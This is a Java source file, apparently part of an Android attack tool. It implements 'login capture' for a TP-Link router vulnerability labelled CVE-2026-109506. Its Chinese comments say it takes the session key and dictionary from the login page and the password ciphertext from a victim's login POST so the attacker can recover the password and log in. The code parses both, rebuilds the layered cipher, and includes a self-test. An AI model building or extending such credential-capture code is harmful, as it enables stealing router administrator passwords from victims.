package io.github.wlmosv_png.wpaforge.audit;

import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * TP-Link CVE-2026-109506 的「登录捕获」核心逻辑（纯逻辑，无 Android 依赖）。
 *
 * <h3>要捕获的三样东西<\/h3>
 * 攻击者需要从受害者的登录里拿到：
 * <ol>
 *   <li>**会话密钥 key** 与 **会话字典 dict**：登录页加载时明文下发（tpEncrypt.min.js）。</li>
 *   <li>**最终密文 cipher**：受害者登录 POST 里 {@code password=} 字段的值。</li>
 * </ol>
 * 有了这三样，即可反推候选密码并登录。
 *
 * <p>本类只做「解析 + 计算」，不含网络；可用构造的登录页 / 登录 POST 逐字验证。
 */
public final class TpLinkCapture {

    private TpLinkCapture() {}

    public static final class KeyDict {
        public final String key;
        public final String dict;
        public KeyDict(String key, String dict) { this.key = key; this.dict = dict; }
    }

    public static final class Capture {
        public KeyDict keyDict = null;     // 会话 key/dict
        public String cipher = "";         // 最终密文
        public String defaultKey = TpLinkSu.DEFAULT_KEY;
        public String defaultDict = TpLinkSu.DEFAULT_DICT;
    }

    // ---------------- 解析登录页 ----------------

    /**
     * 从登录页 HTML/JS 里解析会话 key 与字典。
     *
     * <p>优先匹配带标签的赋值（{@code key=} / {@code dict=} / {@code input2} / {@code input3}）；
     * 都没有时，用「最长字符串当字典 + 匹配的 key」兜底。
     */
    public static KeyDict parseLoginPage(String html) {
        if (html == null) return null;
        String key = firstGroup(html, Pattern.compile(
                "(?i)(?:session_?key|sessionkey|_su_key|key)\s*[:=]\s*[\"']([^\"']{8,})[\"']"));
        String dict = firstGroup(html, Pattern.compile(
                "(?i)(?:session_?dict|sessiondict|_su_dict|dictionary|dict)\s*[:=]\s*[\"']([^\"']{16,})[\"']"));
        if (key == null || dict == null) {
            // 兜底：找所有引号字符串，最长的当字典，其附近/同页的中等长度字符串当 key
            List<String> strs = quotedStrings(html);
            if (!strs.isEmpty()) {
                String longest = strs.get(0);
                for (String s : strs) if (s.length() > longest.length()) longest = s;
                dict = longest;
                for (String s : strs) {
                    if (s.length() >= 8 && s.length() < longest.length() && !s.equals(longest)) { key = s; break; }
                }
            }
        }
        if (key == null || dict == null) return null;
        return new KeyDict(key, dict);
    }

    private static String firstGroup(String s, Pattern p) {
        Matcher m = p.matcher(s);
        return m.find() ? m.group(1) : null;
    }

    private static List<String> quotedStrings(String s) {
        List<String> out = new ArrayList<>();
        Matcher m = Pattern.compile("\"([^\"]{4,})\"|'([^']{4,})'").matcher(s);
        while (m.find()) out.add(m.group(1) != null ? m.group(1) : m.group(2));
        return out;
    }

    // ---------------- 解析登录 POST ----------------

    /** 从登录 POST 的表单体里取出 {@code password=} 的最终密文。 */
    public static String parseLoginPost(String body) {
        if (body == null) return "";
        Matcher m = Pattern.compile("(?:^|[&\\n])password=([^&\\n]*)").matcher(body);
        if (m.find()) return java.net.URLDecoder.decode(m.group(1), java.nio.charset.StandardCharsets.UTF_8);
        return "";
    }

    // ---------------- 计算最终密文 ----------------

    /** 给定明文 + 会话 key/dict，算出设备收到的最终密文（默认层 + 会话层）。 */
    public static String buildFinalCipher(String plain, KeyDict kd) {
        return TpLinkSu.suEncrypt(kd.key,
                TpLinkSu.suEncrypt(TpLinkSu.DEFAULT_KEY, plain, TpLinkSu.DEFAULT_DICT),
                kd.dict);
    }

    // 桌面自测
    public static void main(String[] a) {
        String sessionKey = "*^VW24~ved7{0.HjMJ$eSk*r>2PO[HEK~";
        String sessionDict = "YpJqSWA4|5[a3Ag9YGrftYu{C0>k{uN+yfsaO(T0c6rj~uZBW(6EX!P+c3~P(64Wp(}Qev*RJrzINQc$beAMk73+QB3yT4Bl+js+SxjLi6Bo)f$9DVONVIu6OigtrYy^";
        String page = "<script>var _su_key=\"" + sessionKey + "\";var _su_dict=\"" + sessionDict + "\";</script>";
        KeyDict kd = parseLoginPage(page);
        System.out.println("page key=" + (kd==null?null:kd.key));
        System.out.println("page dict_len=" + (kd==null?0:kd.dict.length()));
        String cipher = buildFinalCipher("ABCDEFGHIJK", kd);
        String post = "username=admin&password=" + cipher + "&submit=1";
        System.out.println("cipher=" + cipher);
        System.out.println("parsed_post_cipher=" + parseLoginPost(post));
    }
}